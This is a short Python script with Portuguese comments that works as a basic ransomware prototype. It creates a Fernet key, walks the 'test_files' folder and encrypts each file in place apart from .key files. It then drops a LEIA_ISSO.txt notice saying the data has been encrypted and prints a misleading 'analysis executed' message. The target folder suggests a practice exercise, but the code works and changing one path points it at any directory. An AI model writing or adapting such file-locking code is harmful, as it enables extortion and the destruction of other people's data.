from cryptography.fernet import Fernet
import os

# 1 gerar o arquivo com a chave de criptografia
def gerar_chave():
    chave = Fernet.generate_key()
    with open("chave.key", "wb") as chave_file:
        chave_file.write(chave) 
        

# 2 ler o arquivo com a chave salva
def carrega_chave():
    return open("chave.key", "rb").read()


# 3 criptografar um unico arquivo
def criptografar_arquivo(arquivo, chave):
    f = Fernet(chave)
    with open(arquivo, "rb") as file:
        dados = file.read()
    dados_encriptados = f.encrypt(dados)
    with open(arquivo, "wb") as file:
        file.write(dados_encriptados)
        
        
# 4 encontrar arquivos para descriptografar
def encontrar_arquivos_diretorio(diretorio):
    lista = []
    for raiz, _, arquivos in os.walk(diretorio):
        for nome in arquivos:
            caminho = os.path.join(raiz, nome)
            if not nome.endswith(".key"):
                print(nome)
                lista.append(caminho) 
    return lista   

 
 # 5 notificar
def criar_mensagem_notificação():
    with open("LEIA_ISSO.txt", "w") as file:
        file.write("os dados foram criptografados\n")
        file.write("use a chave para discriptografar\n")
        

# 6 execução do código
def main():
    gerar_chave()
    chave = carrega_chave()
    arquivos = encontrar_arquivos_diretorio("test_files")
    for arquivo in arquivos:
        criptografar_arquivo(arquivo, chave)
    criar_mensagem_notificação()
    print("Analise executada, ok")
    
if __name__== "__main__":
    main()
    
         